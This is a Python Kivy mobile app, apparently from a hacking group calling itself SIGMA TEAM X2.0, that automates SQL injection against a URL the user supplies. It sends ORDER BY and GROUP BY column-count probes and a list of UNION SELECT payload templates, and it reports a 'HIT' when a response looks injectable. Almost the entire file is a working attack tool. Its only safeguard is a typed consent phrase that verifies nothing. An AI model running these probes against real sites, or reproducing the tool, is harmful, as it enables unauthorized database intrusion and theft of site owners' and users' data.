#!/usr/bin/env python3
import os
import re
import threading
import time
import urllib.error
import urllib.request

from kivy.app import App
from kivy.clock import Clock
from kivy.metrics import dp
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.uix.scrollview import ScrollView
from kivy.uix.spinner import Spinner
from kivy.uix.textinput import TextInput
from kivy.core.window import Window

Window.clearcolor = (0.04, 0.055, 0.08, 1)

CONSENT = "I-OWN-THIS-TARGET"
TITLE = "X2.0 HacKbar Finder"
DEV = "Md Somrat Hossian"

DEFAULT_STEPS = [
    ("simple",     "https://example.com/index.php?id=1+ORDER+BY+{}--+-"),
    ("simple",     "https://example.com/index.php?id=1+GROUP+BY+{}--+-"),
    ("cumulative", "https://example.com/index.php?id=1+ORDER+BY+"),
    ("cumulative", "https://example.com/index.php?id=1+GROUP+BY+"),
]

UNION = {
    "UNION SELECT 1,2,3": "UNION+SELECT+1,2,{}--+-",
    "4X METHOD": "UNION+SELECT+NULL,NULL,NULL,NULL+FROM+dual--+-",
    "UNION SELECT null,null,null": "UNION+SELECT+{}--+-",
    "UNION SELECT '1','2','3'": "UNION+SELECT+'{}','2','3'--+-",
    "UNION(SELECT(1))": "UNION(SELECT({}))--+-",
    "UNION SELECT BOF": "UNION+SELECT+BOF+{}--+-",
    "JOIN METHOD": "JOIN+{}--+-",
    "UNION SELECT 0X (HAXOR)": "UNION+SELECT+0X{}--+-",
    "UNION SELECT ~1,~2,~3": "UNION+SELECT+{}--+-",
}


def fetch(url: str, timeout: float = 10.0):
    try:
        req = urllib.request.Request(
            url, headers={"User-Agent": "X2.0-HacKbar-Finder/1.0"}
        )
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read().decode("utf-8", errors="replace")
            return resp.status, body
    except urllib.error.HTTPError as exc:
        return exc.code, ""
    except Exception:
        return 0, ""


def has_number(html: str) -> bool:
    text = re.sub(r"<script.*?</script>", " ", html, flags=re.S | re.I)
    text = re.sub(r"<style.*?</style>", " ", text, flags=re.S | re.I)
    text = re.sub(r"<[^>]+>", " ", text)
    return bool(re.search(r"\d", text))


class Root(BoxLayout):
    def __init__(self, **kw):
        super().__init__(orientation="vertical", padding=dp(8), spacing=dp(6), **kw)
        self.logs = []
        self.running = False
        self.max_n = 20

        self.add_widget(Label(
            text=TITLE, font_size=dp(18), bold=True,
            color=(0.22, 0.83, 0.33, 1), size_hint_y=None, height=dp(30)))
        self.add_widget(Label(
            text="SIGMA TEAM X2.0 · Save Bangladesh",
            font_size=dp(10), color=(0.55, 0.58, 0.62, 1),
            size_hint_y=None, height=dp(18)))

        self.url = TextInput(
            hint_text="http://target/index.php?id=1",
            multiline=False, size_hint_y=None, height=dp(42))
        self.add_widget(self.url)

        row = BoxLayout(size_hint_y=None, height=dp(40), spacing=dp(6))
        self.mode = Spinner(
            text="auto", values=("auto", "simple", "cumulative"),
            size_hint_x=0.35)
        self.consent = TextInput(
            hint_text="I-OWN-THIS-TARGET", multiline=False)
        row.add_widget(self.mode)
        row.add_widget(self.consent)
        self.add_widget(row)

        self.union_spinner = Spinner(
            text="Union Template (optional)",
            values=["None"] + list(UNION.keys()),
            size_hint_y=None, height=dp(38))
        self.add_widget(self.union_spinner)

        btn_row = BoxLayout(size_hint_y=None, height=dp(44), spacing=dp(6))
        self.run_btn = Button(
            text="Run Scan", background_color=(0.22, 0.83, 0.33, 1))
        self.run_btn.bind(on_press=self.start_scan)
        self.stop_btn = Button(
            text="Stop", background_color=(0.85, 0.2, 0.2, 1), disabled=True)
        self.stop_btn.bind(on_press=self.stop_scan)
        btn_row.add_widget(self.run_btn)
        btn_row.add_widget(self.stop_btn)
        self.add_widget(btn_row)

        self.status = Label(
            text="Ready", font_size=dp(11), color=(0.55, 0.58, 0.62, 1),
            size_hint_y=None, height=dp(20))
        self.add_widget(self.status)

        self.scroll = ScrollView(size_hint=(1, 1))
        self.out = Label(
            text="", halign="left", valign="top",
            size_hint_y=None, color=(0.79, 0.82, 0.85, 1), font_size=dp(11))
        self.out.bind(texture_size=self.resize_out)
        self.scroll.add_widget(self.out)
        self.add_widget(self.scroll)

        self.add_widget(Label(
            text=f"Dev : {DEV}", font_size=dp(10),
            color=(0.55, 0.58, 0.62, 1), size_hint_y=None, height=dp(18)))

    def resize_out(self, *_):
        self.out.height = max(self.out.texture_size[1], dp(100))
        self.out.width = max(self.scroll.width - dp(10), dp(100))
        self.out.text_size = (self.out.width, None)

    def log(self, msg: str):
        def _do(dt):
            self.logs.append(msg)
            self.out.text = "\n".join(self.logs[-300:])
            self.resize_out()
        Clock.schedule_once(_do, 0)

    def stop_scan(self, *_):
        self.running = False
        self.log("Stopped by user.")

    def start_scan(self, *_):
        if self.consent.text.strip() != CONSENT:
            self.log("Consent required: type I-OWN-THIS-TARGET")
            return

        raw_url = self.url.text.strip()
        mode = self.mode.text
        tmpl_choice = self.union_spinner.text

        if mode != "auto":
            if not raw_url:
                self.log("URL required.")
                return
            if mode == "simple" and "{}" not in raw_url:
                self.log("Simple mode needs {} in URL.")
                return

        if tmpl_choice and tmpl_choice != "None" and raw_url:
            raw_url = raw_url.rstrip("/") + "+" + UNION[tmpl_choice]

        self.running = True
        self.logs = []
        self.out.text = ""
        self.run_btn.disabled = True
        self.stop_btn.disabled = False
        self.status.text = "Scanning..."

        if mode == "auto":
            threading.Thread(target=self.worker_auto, daemon=True).start()
        else:
            threading.Thread(
                target=self.worker_single, args=(mode, raw_url), daemon=True
            ).start()

    def worker_single(self, mode: str, url: str):
        self.log(f"Starting {mode}: {url}")
        for i in range(1, self.max_n + 1):
            if not self.running:
                break
            if mode == "simple":
                u = url.format(i)
            else:
                nums = ",".join(str(n) for n in range(1, i + 1))
                u = url + nums

            code, body = fetch(u)
            hit = code == 200 and has_number(body)
            self.log(f"{i}: [{code}] {'HIT' if hit else ''} {u}")
            Clock.schedule_once(
                lambda dt, n=i, c=code: setattr(
                    self.status, "text", f"Step {n} | HTTP {c}"),
                0)
            if hit:
                self.log(f"HIT at step {i}")
                break
            time.sleep(1.0)
        Clock.schedule_once(self.done, 0)

    def worker_auto(self):
        steps = list(DEFAULT_STEPS)
        if self.url.text.strip():
            base = self.url.text.strip().rstrip("/")
            steps = [
                ("simple", f"{base}+ORDER+BY+{{}}--+-"),
                ("simple", f"{base}+GROUP+BY+{{}}--+-"),
                ("cumulative", f"{base}+ORDER+BY+"),
                ("cumulative", f"{base}+GROUP+BY+"),
            ]

        for idx, (mode, pattern) in enumerate(steps, 1):
            if not self.running:
                break
            self.log(f"\n=== Step {idx}/4 ({mode}) ===")
            self.log(pattern)
            for i in range(1, self.max_n + 1):
                if not self.running:
                    break
                if mode == "simple":
                    u = pattern.format(i)
                else:
                    nums = ",".join(str(n) for n in range(1, i + 1))
                    u = pattern + nums

                code, body = fetch(u)
                hit = code == 200 and has_number(body)
                self.log(f"  {i}: [{code}] {'HIT' if hit else ''} {u}")
                Clock.schedule_once(
                    lambda dt, s=idx, n=i, c=code: setattr(
                        self.status, "text",
                        f"Step {s}/4 | Probe {n} | HTTP {c}"),
                    0)
                if hit:
                    self.log(f"HIT in step {idx} at probe {i}")
                    self.running = False
                    break
                time.sleep(1.0)
            if not self.running:
                break

        Clock.schedule_once(self.done, 0)

    def done(self, dt=None):
        self.running = False
        self.run_btn.disabled = False
        self.stop_btn.disabled = True
        self.status.text = "Finished."


class HackbarFinderApp(App):
    def build(self):
        self.title = TITLE
        return Root()


if __name__ == "__main__":
    HackbarFinderApp().run()